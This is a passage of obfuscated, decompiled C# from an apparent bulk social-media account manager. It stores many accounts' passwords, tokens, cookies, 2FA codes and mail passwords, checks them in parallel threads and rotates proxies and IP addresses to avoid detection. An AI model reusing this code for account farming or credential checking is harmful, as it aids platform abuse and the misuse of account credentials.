					GClass22.AB214B09(E2353C8F, bool_0: true);
				}
			}
			catch (Exception)
			{
			}
		});
	}

	private void E2353C8F_KeyDown(object sender, KeyEventArgs e)
	{
		if (e.KeyValue == 32)
		{
			B1A77D35("ToggleCheck");
		}
	}

	private void FF8E3214(string string_2)
	{
		try
		{
			List<string> list = new List<string>();
			for (int i = 0; i < E2353C8F.Rows.Count; i++)
			{
				if (Convert.ToBoolean(method_132(i, "cChose")))
				{
					list.Add(method_132(i, "cId"));
				}
			}
			if (list.Count == 0)
			{
				GClass24.A83252B5("Vui lo\u0300ng cho\u0323n ta\u0300i khoa\u0309n câ\u0300n câ\u0323p nhâ\u0323t!", 3);
			}
			else
			{
				GClass6.smethod_29(new fUpdateData(this, string_2));
			}
		}
		catch
		{
		}
	}

	private void C4B4DE2D_Click(object sender, EventArgs e)
	{
		FF8E3214("Password");
	}

	private void method_106(object sender, EventArgs e)
	{
		FF8E3214("Token");
	}

	private void A9030310(object sender, EventArgs e)
	{
		FF8E3214("Cookie");
	}

	private void B62E7A1D(object sender, EventArgs e)
	{
		FF8E3214("Mail|pass");
	}

	private void A4BF0C12(object sender, EventArgs e)
	{
		FF8E3214("2FA");
	}

	private void toolStripMenuItem_6_Click(object sender, EventArgs e)
	{
		btnLoadAcc_Click(null, null);
	}

	private void btnDeleteFile_Click(object sender, EventArgs e)
	{
		int selectedIndex = cbbThuMuc.SelectedIndex;
		if (GClass24.smethod_0(string.Format(GClass18.EB2AF72C("Bạn có thực sự muốn xóa thư mục [{0}] không?"), cbbThuMuc.Text)) == DialogResult.Yes)
		{
			if (C68154AC.smethod_4(cbbThuMuc.SelectedValue.ToString()))
			{
				GClass24.A83252B5(string.Format(GClass18.EB2AF72C("Xoá thành công thư mục [{0}] !"), cbbThuMuc.Text));
				AE1EDBBD();
				cbbThuMuc.SelectedIndex = selectedIndex - 1;
			}
			else
			{
				GClass24.A83252B5(string.Format(GClass18.EB2AF72C("Không thể xóa thư mục [{0}] !"), cbbThuMuc.Text), 2);
			}
		}
	}

	private void B2A6EBAE(object sender, EventArgs e)
	{
		if (!bool_0 || cbbThuMuc.SelectedValue == null || !GClass25.smethod_0(cbbThuMuc.SelectedValue.ToString()) || (cbbThuMuc.SelectedValue.ToString() != "999999" && int_1 == cbbThuMuc.SelectedIndex))
		{
			return;
		}
		string text = cbbThuMuc.SelectedValue.ToString();
		string text2 = text;
		if (!(text2 == "-2"))
		{
			if (!(text2 == "999999"))
			{
				method_2(D1327A8C());
			}
			else
			{
				GClass6.smethod_29(new fChonThuMuc());
				if (!fChonThuMuc.B6B98A22 || fChonThuMuc.list_0 == null || fChonThuMuc.list_0.Count == 0)
				{
					bool_0 = false;
					cbbThuMuc.SelectedIndex = ((int_1 == -1) ? 1 : int_1);
					bool_0 = true;
				}
				else
				{
					method_2(fChonThuMuc.list_0);
				}
			}
		}
		else
		{
			method_2();
		}
		int_1 = cbbThuMuc.SelectedIndex;
		if (cbbThuMuc.SelectedValue != null)
		{
			string text3 = cbbThuMuc.SelectedValue.ToString();
			if (text3 == "-2" || text3 == "999999")
			{
				btnDeleteFile.BackColor = Color.Gray;
				btnDeleteFile.Enabled = false;
				FB165181.BackColor = Color.Gray;
				FB165181.Enabled = false;
			}
			else
			{
				btnDeleteFile.BackColor = Color.White;
				btnDeleteFile.Enabled = true;
				FB165181.BackColor = Color.White;
				FB165181.Enabled = true;
			}
		}
	}

	private void EC226515(object sender, EventArgs e)
	{
		BF159C3C("cEmail|cPassMail");
	}

	private void uidPassTokenCookieMailPassMailToolStripMenuItem_Click(object sender, EventArgs e)
	{
		BF159C3C("cUid|cPassword|cToken|cCookies|cEmail|cPassMail");
	}

	private void method_107()
	{
		try
		{
			lblCountTotal.Text = E2353C8F.Rows.Count.ToString();
		}
		catch
		{
		}
	}

	private void A02EB78D(int int_3 = -1)
	{
		if (int_3 == -1)
		{
			int_3 = 0;
			for (int i = 0; i < E2353C8F.Rows.Count; i++)
			{
				if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					int_3++;
				}
			}
		}
		lblCountSelect.Text = int_3.ToString();
	}

	private void CE2FE606(int int_3, bool bool_6 = false)
	{
		int D62023BF = 0;
		int int_4 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		GClass21.smethod_0("configGeneral").method_1("token");
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count && !E638E032.smethod_3())
			{
				if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					if (D62023BF < int_4)
					{
						Interlocked.Increment(ref D62023BF);
						int int_5 = num++;
						new Thread((ThreadStart)delegate
						{
							method_123(int_5, GClass18.EB2AF72C("Đang kiểm tra..."));
							switch (int_3)
							{
							case 0:
								C396D1A4(int_5);
								break;
							case 1:
								A0A5FB34(int_5);
								break;
							case 2:
								method_109(int_5);
								break;
							case 3:
								method_111(int_5);
								break;
							case 4:
								B5B49D9D(int_5);
								break;
							case 5:
								method_108(int_5, bool_6);
								break;
							case 6:
								method_112(int_5, bool_6);
								break;
							case 7:
								D2BB830C(int_5);
								break;
							}
							Interlocked.Decrement(ref D62023BF);
						}).Start();
					}
					else
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
				}
				else
				{
					num++;
				}
			}
			int tickCount = Environment.TickCount;
			while (D62023BF > 0 && Environment.TickCount - tickCount <= 60000)
			{
				GClass6.smethod_47(1.0);
			}
			method_105("stop");
		}).Start();
	}

	private void method_108(int D7025429, bool D4BA6A9C)
	{
		try
		{
			string text = method_132(D7025429, "cId");
			string text2 = method_132(D7025429, "cUid");
			string text3 = "";
			int a72E3CB = 0;
			if (D4BA6A9C)
			{
				text3 = method_132(D7025429, "cProxy");
				a72E3CB = (text3.EndsWith("*1") ? 1 : 0);
				if (text3.EndsWith("*0") || text3.EndsWith("*1"))
				{
					text3 = text3.Substring(0, text3.Length - 2);
				}
			}
			string text4 = "";
			string text5 = ADBF772A.smethod_6(text2, text3, a72E3CB);
			if (text5.StartsWith("0|"))
			{
				if (ADBF772A.smethod_5(text2).StartsWith("0|"))
				{
					method_123(D7025429, GClass18.EB2AF72C("Tài khoản Die!"));
					method_124(D7025429, "Die");
				}
				else
				{
					method_123(D7025429, GClass18.EB2AF72C("Không check đươ\u0323c!"));
				}
			}
			else if (text5.StartsWith("1|") && text5.TrimEnd('|') != "1")
			{
				string[] array = text5.Split('|');
				string text6 = array[1];
				string text7 = array[4].ToLower();
				string text8 = array[2];
				string text9 = array[3];
				C68154AC.AA08090C(text, "name|friends|dateCreateAcc|gender", text6 + "|" + text8 + "|" + text9 + "|" + text7, bool_0: false);
				method_127(D7025429, "cName", text6, bool_6: false);
				method_127(D7025429, "cFriend", text8, bool_6: false);
				method_127(D7025429, "cDateCreateAcc", text9, bool_6: false);
				method_127(D7025429, "cGender", text7, bool_6: false);
				method_124(D7025429, "Live");
				text4 = GClass18.EB2AF72C("Câ\u0323p nhâ\u0323t thông tin tha\u0300nh công!");
				method_123(D7025429, text4);
			}
			else
			{
				method_123(D7025429, GClass18.EB2AF72C("Không check đươ\u0323c!"));
			}
		}
		catch
		{
			method_123(D7025429, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
	}

	private void B5B49D9D(int AF1CC19C)
	{
		try
		{
			string text = method_132(AF1CC19C, "cEmail");
			string text2 = method_132(AF1CC19C, "cPassMail");
			string f42BF20A = method_132(AF1CC19C, "cOAuth2");
			if (text == "" || text2 == "")
			{
				method_123(AF1CC19C, GClass18.EB2AF72C("Không tìm thấy mail!"));
			}
			else if (MaxCareLibPro.Hotmail9.CheckHotmail9(text))
			{
				if (MaxCareLibPro.Hotmail9.GetTokenHotmail9(text, text2) != "")
				{
					method_123(AF1CC19C, GClass18.EB2AF72C("Success!"));
					method_134(AF1CC19C, 2);
				}
				else
				{
					method_123(AF1CC19C, GClass18.EB2AF72C("Fail!"));
					method_134(AF1CC19C, 1);
				}
			}
			else if (F70BFBB6.smethod_0(text, text2, f42BF20A))
			{
				method_123(AF1CC19C, GClass18.EB2AF72C("Success!"));
				method_134(AF1CC19C, 2);
			}
			else
			{
				method_123(AF1CC19C, GClass18.EB2AF72C("Fail!"));
				method_134(AF1CC19C, 1);
			}
		}
		catch (Exception)
		{
			method_123(AF1CC19C, GClass18.EB2AF72C("Lỗi!"));
		}
	}

	private void D2BB830C(int int_3)
	{
		try
		{
			string text = method_132(int_3, "cName");
			string text2 = "";
			text2 = ((text.Trim() == "") ? GClass18.EB2AF72C("Không tìm thấy tên!") : ((!GClass6.smethod_63(text)) ? GClass18.EB2AF72C("No") : GClass18.EB2AF72C("Yes")));
			method_123(int_3, text2);
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
	}

	private void C396D1A4(int E3A1949E)
	{
		try
		{
			method_132(E3A1949E, "cId");
			string text = method_132(E3A1949E, "cUid");
			if (!GClass6.IsUid(text))
			{
				method_123(E3A1949E, GClass18.EB2AF72C("Uid không hợp lệ!"));
				return;
			}
			string text2 = "";
			string text3 = "";
			string text4 = ADBF772A.smethod_5(text);
			if (text4.StartsWith("0|"))
			{
				text2 = "Die";
				text3 = "Wall die";
			}
			else if (text4.StartsWith("1|"))
			{
				text2 = "Live";
				text3 = "Wall live";
			}
			else
			{
				text3 = GClass18.EB2AF72C("Không check được!");
			}
			method_123(E3A1949E, text3);
			if (text2 != "")
			{
				method_124(E3A1949E, text2);
			}
		}
		catch
		{
			method_123(E3A1949E, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
	}

	private void A0A5FB34(int int_3)
	{
		try
		{
			string text = "";
			method_132(int_3, "cId");
			string e929A = method_132(int_3, "cCookies");
			string text2 = method_132(int_3, "cToken");
			if (text2.Trim() == "")
			{
				method_123(int_3, GClass18.EB2AF72C("Token trô\u0301ng!"));
				return;
			}
			string text3 = method_132(int_3, "cUseragent").Trim();
			(string proxy, int typeProxy) tuple = method_110(int_3);
			string item = tuple.proxy;
			int item2 = tuple.typeProxy;
			string text4 = "";
			if (!ADBF772A.smethod_7(e929A, text2, text3, item, item2))
			{
				text4 = "Token die";
			}
			else
			{
				text = "Live";
				text4 = "Token live";
			}
			method_123(int_3, text4);
			if (text != "")
			{
				method_124(int_3, text);
			}
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
	}

	private void method_109(int int_3)
	{
		try
		{
			string text = "";
			method_132(int_3, "cId");
			string text2 = method_132(int_3, "cCookies");
			if (text2.Trim() == "")
			{
				method_123(int_3, GClass18.EB2AF72C("Cookie trô\u0301ng!"));
				return;
			}
			string bBA674AD = method_132(int_3, "cUseragent").Trim();
			(string proxy, int typeProxy) tuple = method_110(int_3);
			string item = tuple.proxy;
			int item2 = tuple.typeProxy;
			string text3 = "";
			if (!ADBF772A.smethod_0(text2, bBA674AD, item, item2).StartsWith("1|"))
			{
				text3 = "Cookie die";
			}
			else
			{
				text = "Live";
				text3 = "Cookie live";
			}
			method_123(int_3, text3);
			if (text != "")
			{
				method_124(int_3, text);
			}
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
	}

	private (string proxy, int typeProxy) method_110(int B882AD10)
	{
		string text = "";
		int item = 0;
		if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 9)
		{
			text = method_132(B882AD10, "cProxy");
			item = (text.EndsWith("*1") ? 1 : 0);
			if (text.EndsWith("*0") || text.EndsWith("*1"))
			{
				text = text.Substring(0, text.Length - 2);
			}
		}
		return (text, item);
	}

	private void method_111(int D184839E)
	{
		string text = method_132(D184839E, "cCookies");
		if (text.Trim() == "")
		{
			method_123(D184839E, GClass18.EB2AF72C("Cookie trô\u0301ng!"));
			return;
		}
		var (c383BC, dE94FB) = method_110(D184839E);
		method_123(D184839E, GClass18.EB2AF72C("Checking..."));
		method_18(D184839E, "", text, c383BC, dE94FB);
	}

	private void D126AF35_Click(object sender, EventArgs e)
	{
		CE2FE606(0);
	}

	private void C2974C88_Click(object sender, EventArgs e)
	{
		if (GClass24.smethod_0("Tính năng này có thể khiến tài khoản bị khóa, bạn vẫn muốn sử dụng?") != DialogResult.No)
		{
			CE2FE606(1);
		}
	}

	private void toolStripMenuItem_5_Click(object sender, EventArgs e)
	{
		CE2FE606(3);
	}

	private void mailToolStripMenuItem_Click(object sender, EventArgs e)
	{
		BF159C3C("cEmail");
	}

	private void EA280D88(object sender, EventArgs e)
	{
		try
		{
			if (CFA08599.SelectedIndex == -1)
			{
				GClass24.A83252B5("Vui lòng chọn kiểu tìm kiếm!", 3);
				return;
			}
			string columnName = CFA08599.SelectedValue.ToString();
			string text = C994F02F.Text.Trim();
			if (text == "")
			{
				GClass24.A83252B5("Vui lòng nhập nội dung tìm kiếm!", 3);
				return;
			}
			List<int> list = new List<int>();
			text = GClass6.smethod_65(text.ToLower());
			for (int i = 0; i < E2353C8F.RowCount; i++)
			{
				string text2 = E2353C8F.Rows[i].Cells[columnName].Value.ToString();
				text2 = GClass6.smethod_65(text2.ToLower());
				text = GClass6.smethod_65(text.ToLower());
				if (text2.Contains(text))
				{
					list.Add(i);
				}
			}
			int index = 0;
			int num = -1;
			try
			{
				num = E2353C8F.CurrentRow.Index;
			}
			catch
			{
				num = -1;
			}
			if (list.Count <= 0)
			{
				return;
			}
			if (num >= list[list.Count - 1])
			{
				index = 0;
			}
			else
			{
				for (int j = 0; j < list.Count; j++)
				{
					if (num < list[j])
					{
						index = j;
						break;
					}
				}
			}
			int index2 = list[index];
			E2353C8F.CurrentCell = E2353C8F.Rows[index2].Cells[columnName];
			E2353C8F.ClearSelection();
			E2353C8F.Rows[index2].Selected = true;
		}
		catch (Exception)
		{
		}
	}

	private void A3941C33_Click(object sender, EventArgs e)
	{
		if (E638E032.smethod_1())
		{
			BF159C3C("cUid|cPassword|cToken|cCookies|cEmail|cPassMail|cFa2");
		}
	}

	private void D51CD119_Click(object sender, EventArgs e)
	{
		Hide();
		GClass21.smethod_0("settingLogin").method_6("UserName", "");
		GClass21.smethod_0("settingLogin").method_6("PassWord", "");
		GClass21.smethod_2("settingLogin");
		fActive fActive2 = new fActive("");
		fActive2.ShowInTaskbar = true;
		fActive2.ShowDialog();
	}

	private void B9870520()
	{
		for (int i = 0; i < E2353C8F.RowCount; i++)
		{
			method_127(i, "cSTT", i + 1);
		}
	}

	private void AD3A2896(object sender, EventArgs e)
	{
		if (E638E032.smethod_1())
		{
			BF159C3C("cFa2");
		}
	}

	private void toolStripMenuItem_30_Click(object sender, EventArgs e)
	{
		CE2FE606(6);
	}

	private void method_112(int A5BB6B92, bool B98E8414)
	{
		try
		{
			string text = "";
			int b6385AA = 0;
			if (B98E8414)
			{
				text = method_132(A5BB6B92, "cProxy");
				b6385AA = (text.EndsWith("*1") ? 1 : 0);
				if (text.EndsWith("*0") || text.EndsWith("*1"))
				{
					text = text.Substring(0, text.Length - 2);
				}
			}
			string b737991D = E2353C8F.Rows[A5BB6B92].Cells["cUid"].Value.ToString();
			switch (ADBF772A.E19745A2(b737991D, text, b6385AA))
			{
			case "2":
				method_123(A5BB6B92, GClass18.EB2AF72C("Không check được!"));
				break;
			case "1":
				method_123(A5BB6B92, GClass18.EB2AF72C("Đa\u0303 co\u0301 avatar!"));
				A5325FBA(A5BB6B92, "cAvatar", "Yes", "avatar");
				break;
			case "0":
				method_123(A5BB6B92, GClass18.EB2AF72C("Không co\u0301 avatar!"));
				A5325FBA(A5BB6B92, "cAvatar", "No", "avatar");
				break;
			}
		}
		catch
		{
			method_123(A5BB6B92, "Lỗi!");
		}
	}

	private void FFBE1797(object sender, EventArgs e)
	{
		try
		{
			List<string> list = new List<string>();
			List<string> list2 = new List<string>();
			for (int i = 0; i < E2353C8F.RowCount; i++)
			{
				if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					string item = method_132(i, "cUid");
					if (list2.Contains(item))
					{
						list.Add(item);
					}
					else
					{
						list2.Add(item);
					}
				}
			}
			if (list.Count == 0)
			{
				GClass24.A83252B5("Không có tài khoản trùng nhau!");
				return;
			}
			List<string> e2B = GClass6.FF1E10BB(list);
			DataTable dataTable = C68154AC.F933BC34(e2B);
			dataTable.DefaultView.Sort = "uid ASC";
			dataTable = dataTable.DefaultView.ToTable();
			E2353C8F.Rows.Clear();
			E3A81EBD(dataTable);
		}
		catch (Exception)
		{
		}
	}

	private void CD9E1A2F(object sender, EventArgs e)
	{
		if (GClass24.smethod_0(string.Format(GClass18.EB2AF72C("Bạn có chắc muốn xóa Profile của {0} tài khoản?"), method_119())) != DialogResult.Yes)
		{
			return;
		}
		int int_0 = 0;
		int int_1 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		if (CD035E01.D38A6B2C())
		{
			Dictionary<string, string> dictionary_0 = CD035E01.smethod_2();
			new Thread((ThreadStart)delegate
			{
				int num2 = 0;
				while (num2 < E2353C8F.Rows.Count)
				{
					if (!Convert.ToBoolean(method_132(num2, "cChose")))
					{
						num2++;
					}
					else if (int_0 >= int_1)
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
					else
					{
						Interlocked.Increment(ref int_0);
						int F8A8F63F = num2++;
						new Thread((ThreadStart)delegate
						{
							method_123(F8A8F63F, GClass18.EB2AF72C("Đang xo\u0301a profile..."));
							string text = E2353C8F.Rows[F8A8F63F].Cells["cUid"].Value.ToString();
							if (text.Trim() == "")
							{
								method_123(F8A8F63F, GClass18.EB2AF72C("Không ti\u0300m thâ\u0301y UID!"));
							}
							else
							{
								string text2 = (dictionary_0.ContainsKey(text) ? dictionary_0[text] : "");
								if (text2 == "")
								{
									method_123(F8A8F63F, GClass18.EB2AF72C("Chưa tạo profile!"));
								}
								else if (CD035E01.CB3365A5(text2))
								{
									method_123(F8A8F63F, GClass18.EB2AF72C("Xóa profile thành công!"));
									A5325FBA(F8A8F63F, "cProfile", "No", "profile");
								}
								else
								{
									method_123(F8A8F63F, GClass18.EB2AF72C("Xóa profile thâ\u0301t ba\u0323i!"));
								}
							}
							Interlocked.Decrement(ref int_0);
						}).Start();
					}
				}
			}).Start();
			return;
		}
		new Thread((ThreadStart)delegate
		{
			int num = 0;
			while (num < E2353C8F.Rows.Count)
			{
				if (!Convert.ToBoolean(method_132(num, "cChose")))
				{
					num++;
				}
				else if (int_0 >= int_1)
				{
					Application.DoEvents();
					Thread.Sleep(200);
				}
				else
				{
					Interlocked.Increment(ref int_0);
					int int_2 = num++;
					new Thread((ThreadStart)delegate
					{
						method_123(int_2, GClass18.EB2AF72C("Đang xo\u0301a profile..."));
						method_113(int_2);
						Interlocked.Decrement(ref int_0);
					}).Start();
				}
			}
		}).Start();
	}

	private void method_113(int int_3)
	{
		try
		{
			string f = E2353C8F.Rows[int_3].Cells["cId"].Value.ToString();
			string text = E2353C8F.Rows[int_3].Cells["cUid"].Value.ToString();
			if (text.Trim() == "")
			{
				method_123(int_3, GClass18.EB2AF72C("Chưa tạo profile!"));
				return;
			}
			string path = GClass21.smethod_3() + "\\" + text;
			if (Directory.Exists(path))
			{
				Directory.Delete(path, recursive: true);
				method_123(int_3, GClass18.EB2AF72C("Xóa profile thành công!"));
				method_127(int_3, "cProfile", "No");
				C68154AC.smethod_9(f, "profile", "No");
			}
			else
			{
				method_123(int_3, GClass18.EB2AF72C("Chưa tạo profile!"));
			}
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Xóa profile thất bại!"));
		}
	}

	private void F383648F_Click(object sender, EventArgs e)
	{
		int FAB2DD80 = 0;
		int int_0 = 10;
		if (CD035E01.D38A6B2C())
		{
			List<string> list_0 = CD035E01.smethod_1();
			new Thread((ThreadStart)delegate
			{
				int num2 = 0;
				while (num2 < E2353C8F.RowCount)
				{
					if (!Convert.ToBoolean(method_132(num2, "cChose")))
					{
						num2++;
					}
					else if (FAB2DD80 >= int_0)
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
					else
					{
						Interlocked.Increment(ref FAB2DD80);
						int int_2 = num2++;
						new Thread((ThreadStart)delegate
						{
							method_123(int_2, "Check profile...");
							method_132(int_2, "cId");
							string text = method_132(int_2, "cUid");
							if (text == "")
							{
								method_123(int_2, GClass18.EB2AF72C("Không ti\u0300m thâ\u0301y UID!"));
							}
							else if (list_0.Contains(text))
							{
								method_123(int_2, GClass18.EB2AF72C("Đã có profile!"));
								A5325FBA(int_2, "cProfile", "Yes", "profile");
							}
							else
							{
								method_123(int_2, GClass18.EB2AF72C("Chưa tạo profile!"));
								A5325FBA(int_2, "cProfile", "No", "profile");
							}
							Interlocked.Decrement(ref FAB2DD80);
						}).Start();
					}
				}
			}).Start();
			return;
		}
		string FFAC588B = GClass21.smethod_3();
		new Thread((ThreadStart)delegate
		{
			int num = 0;
			while (num < E2353C8F.RowCount)
			{
				if (!Convert.ToBoolean(method_132(num, "cChose")))
				{
					num++;
				}
				else if (FAB2DD80 >= int_0)
				{
					Application.DoEvents();
					Thread.Sleep(200);
				}
				else
				{
					Interlocked.Increment(ref FAB2DD80);
					int int_ = num++;
					new Thread((ThreadStart)delegate
					{
						method_123(int_, "Check profile...");
						method_114(int_, FFAC588B);
						Interlocked.Decrement(ref FAB2DD80);
					}).Start();
				}
			}
		}).Start();
	}

	private void method_114(int int_3, string BA0E2A31)
	{
		try
		{
			method_132(int_3, "cId");
			string text = method_132(int_3, "cUid");
			if (text == "")
			{
				method_123(int_3, GClass18.EB2AF72C("Không ti\u0300m thâ\u0301y UID!"));
				return;
			}
			BA0E2A31 = BA0E2A31 + "\\" + text;
			if (Directory.Exists(BA0E2A31))
			{
				method_123(int_3, GClass18.EB2AF72C("Đã có profile!"));
				A5325FBA(int_3, "cProfile", "Yes", "profile");
			}
			else
			{
				method_123(int_3, GClass18.EB2AF72C("Chưa tạo profile!"));
				A5325FBA(int_3, "cProfile", "No", "profile");
			}
		}
		catch
		{
		}
	}

	private void BF3ED1B2(object sender, EventArgs e)
	{
		try
		{
			if (GClass24.smethod_0("Ti\u0301nh năng na\u0300y se\u0303 xo\u0301a profile cu\u0309a như\u0303ng ta\u0300i khoa\u0309n không co\u0301 trên tool, ba\u0323n co\u0301 muô\u0301n tiê\u0301p tu\u0323c?") != DialogResult.No)
			{
				GClass6.smethod_29(new fClearProfile());
			}
		}
		catch (Exception ex)
		{
			GClass24.A83252B5(ex.ToString(), 3);
		}
	}

	private void pictureBox1_DoubleClick(object sender, EventArgs e)
	{
		GClass6.KillProcess("chrome");
	}

	private void DD14212A(object sender, ToolStripItemClickedEventArgs e)
	{
	}

	private void A4AC871D(object sender, EventArgs e)
	{
		if (E638E032.smethod_1())
		{
			BF159C3C("cUid|cPassword|cFa2");
		}
	}

	private void toolStripMenuItem_0_Click(object sender, EventArgs e)
	{
		GClass8 F3BC5D1F = new GClass8();
		GClass6.smethod_29(new fCauHinhChung(ref F3BC5D1F));
		if (F3BC5D1F.method_5("isChangePathDatabase"))
		{
			AE1EDBBD(1);
			method_2(D1327A8C());
		}
	}

	private void toolStripMenuItem_11_Click(object sender, EventArgs e)
	{
		try
		{
			List<string> list = method_3("cUid|cPassword|cToken|cCookies|cEmail|cEmail2|cPassMail|cFa2|cUseragent|cProxy|cName|cGender|cFollow|cFriend|cGroup|cBirthday|cDateCreateAcc|cGhiChu|cLocation|cMailRecovery|cPassMailRecovery|cInteractEnd|cDating|cAds|cBM|cHometown|cCurrentCity|cStatus|cOAuth2");
			if (list.Count <= 0)
			{
				GClass24.A83252B5("Vui lòng chọn danh sách tài khoản muốn copy thông tin!", 3);
			}
			else
			{
				GClass6.smethod_29(new fCopy(list));
			}
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(null, exception_, "Error Copy");
		}
	}

	private void ACB954BC_Click(object sender, EventArgs e)
	{
		BF159C3C("cMa2Fa");
	}

	private void E883C20E(object sender, EventArgs e)
	{
	}

	private void method_115(int int_3)
	{
		int int_4 = 0;
		int int_5 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		string DD06D1A9 = GClass21.smethod_0("configGeneral").method_1("token");
		string string_0 = GClass21.smethod_0("configGeneral").method_1("cookie");
		if (int_3 == 0 && !ADBF772A.smethod_7(string_0, DD06D1A9, "", ""))
		{
			string text = "";
			text = ((!ADBF772A.smethod_0(string_0, "", "", 0).StartsWith("1|")) ? "Cookie die!" : "Token die!");
			GClass24.A83252B5(text, 3);
			return;
		}
		if (int_3 == 4 && ADBF772A.smethod_0(string_0, "", "", 0).StartsWith("0|"))
		{
			GClass24.A83252B5("Vui lòng kiểm tra lại cookie trung gian!", 3);
			return;
		}
		E638E032.smethod_4(E0B0C4B5: false);
		bool bool_0 = false;
		bool C5B7B40F = false;
		bool B408A896 = false;
		int C509D7B0 = 0;
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			switch (int_3)
			{
			case 0:
			{
				int num3 = 0;
				while (num3 < E2353C8F.Rows.Count && !E638E032.smethod_3())
				{
					if (Convert.ToBoolean(E2353C8F.Rows[num3].Cells["cChose"].Value))
					{
						if (int_4 < int_5)
						{
							Interlocked.Increment(ref int_4);
							int D81849A9 = num3++;
							new Thread((ThreadStart)delegate
							{
								method_123(D81849A9, GClass18.EB2AF72C("Đang kiểm tra..."));
								if (!D9ABA3AA(D81849A9, string_0, DD06D1A9, bool_6: true))
								{
									E638E032.smethod_4(E0B0C4B5: true);
									bool_0 = true;
								}
								Interlocked.Decrement(ref int_4);
							}).Start();
						}
						else
						{
							Application.DoEvents();
							Thread.Sleep(200);
						}
					}
					else
					{
						num3++;
					}
				}
				goto default;
			}
			case 1:
			{
				int num4 = 0;
				while (num4 < E2353C8F.Rows.Count && !E638E032.smethod_3())
				{
					if (!Convert.ToBoolean(E2353C8F.Rows[num4].Cells["cChose"].Value))
					{
						num4++;
						continue;
					}
					if (int_4 < int_5)
					{
						Interlocked.Increment(ref int_4);
						int int_6 = num4++;
						new Thread((ThreadStart)delegate
						{
							method_123(int_6, GClass18.EB2AF72C("Đang kiểm tra..."));
							BF213A3C(int_6);
							Interlocked.Decrement(ref int_4);
						}).Start();
						continue;
					}
					if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") != 1 && GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") != 2)
					{
						GClass6.smethod_47(1.0);
						continue;
					}
					while (int_4 > 0)
					{
						GClass6.smethod_47(1.0);
					}
					if (E638E032.smethod_3())
					{
						break;
					}
					Interlocked.Increment(ref C509D7B0);
					if (C509D7B0 < Convert.ToInt32((GClass21.smethod_0("configGeneral").method_1("ip_nudChangeIpCount") == "") ? "1" : GClass21.smethod_0("configGeneral").method_1("ip_nudChangeIpCount")))
					{
						continue;
					}
					for (int j = 0; j < 3; j++)
					{
						B408A896 = GClass6.smethod_60(GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"), GClass21.smethod_0("configGeneral").method_4("typeDcom"), GClass21.smethod_0("configGeneral").method_1("ip_txtProfileNameDcom"), GClass21.smethod_0("configGeneral").method_1("txtUrlHilink"), GClass21.smethod_0("configGeneral").method_4("ip_cbbHostpot"), GClass21.smethod_0("configGeneral").method_1("ip_txtNordVPN"));
						if (B408A896)
						{
							break;
						}
					}
					if (B408A896)
					{
						C509D7B0 = 0;
						continue;
					}
					goto IL_036c;
				}
				goto default;
			}
			case 2:
			{
				int num2 = 0;
				while (num2 < E2353C8F.Rows.Count && !E638E032.smethod_3())
				{
					if (!Convert.ToBoolean(E2353C8F.Rows[num2].Cells["cChose"].Value))
					{
						num2++;
						continue;
					}
					if (int_4 < int_5)
					{
						Interlocked.Increment(ref int_4);
						int int_7 = num2++;
						new Thread((ThreadStart)delegate
						{
							method_123(int_7, GClass18.EB2AF72C("Đang kiểm tra..."));
							EDB77300(int_7);
							Interlocked.Decrement(ref int_4);
						}).Start();
						continue;
					}
					if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") != 1 && GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") != 2)
					{
						GClass6.smethod_47(1.0);
						continue;
					}
					while (int_4 > 0)
					{
						GClass6.smethod_47(1.0);
					}
					if (E638E032.smethod_3())
					{
						break;
					}
					Interlocked.Increment(ref C509D7B0);
					if (C509D7B0 < Convert.ToInt32((GClass21.smethod_0("configGeneral").method_1("ip_nudChangeIpCount") == "") ? "1" : GClass21.smethod_0("configGeneral").method_1("ip_nudChangeIpCount")))
					{
						continue;
					}
					for (int i = 0; i < 3; i++)
					{
						B408A896 = GClass6.smethod_60(GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"), GClass21.smethod_0("configGeneral").method_4("typeDcom"), GClass21.smethod_0("configGeneral").method_1("ip_txtProfileNameDcom"), GClass21.smethod_0("configGeneral").method_1("txtUrlHilink"), GClass21.smethod_0("configGeneral").method_4("ip_cbbHostpot"), GClass21.smethod_0("configGeneral").method_1("ip_txtNordVPN"));
						if (B408A896)
						{
							break;
						}
					}
					if (B408A896)
					{
						C509D7B0 = 0;
						continue;
					}
					goto IL_05e7;
				}
				goto default;
			}
			case 4:
			{
				int num = 0;
				while (num < E2353C8F.Rows.Count && !E638E032.smethod_3())
				{
					if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
					{
						if (int_4 < int_5)
						{
							Interlocked.Increment(ref int_4);
							int E39DD6BE = num++;
							new Thread((ThreadStart)delegate
							{
								method_123(E39DD6BE, GClass18.EB2AF72C("Đang kiểm tra..."));
								if (!method_116(E39DD6BE, string_0))
								{
									E638E032.smethod_4(E0B0C4B5: true);
									C5B7B40F = true;
								}
								Interlocked.Decrement(ref int_4);
							}).Start();
						}
